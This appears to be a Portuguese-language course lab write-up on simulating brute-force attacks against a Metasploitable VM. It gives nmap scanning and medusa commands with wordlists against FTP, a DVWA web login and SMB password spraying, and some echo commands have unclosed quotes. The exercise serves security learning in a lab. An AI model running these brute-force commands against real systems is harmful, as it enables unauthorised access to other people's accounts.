# simulando um ataque de brute force no metaspoitable
atividade de curso de cybersegurança da dio

após criar e configurar as máquinas virtuais faço o ping, para verificar se o sistema está conectado e reage a chamadas para isso usei ping -c 3 192.168.56.101

depois listar as portas e suas versões com nmap -sV -p 21,22,80,445,139 192.168.56.101

após isso tentar logar com o ftp para ver se esse serviço está ativo

ftp 192.168.56.101

depois crio a lista que será usado para o ataque, dentre elas o usuário e senha corretos:

echo -e "user\nmsfadmin\nadmin\nroot > users.txt

echo -e "123456\npassword\nqwerty\nmsfadmin > pass.txt

aqui já dá para atacar, tendo sucesso

medusa -h 192.168.56.101 -U users.txt -P pass.txt -Mftp -t 6

aqui para atacar o site onde realiza o login, verificando a resposta do servidor, caso possua Login failed é considerado falho

medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php'\
-m FORM:'username="USER"&password="PASS"&Login=Login'\
-m 'FAIL=Login failed' -t 6

aqui mais listas para um outro ataque

echo -e "user\nmsfadmin\nservide" > smb_users.txt


echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

e um ataque parecido

medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
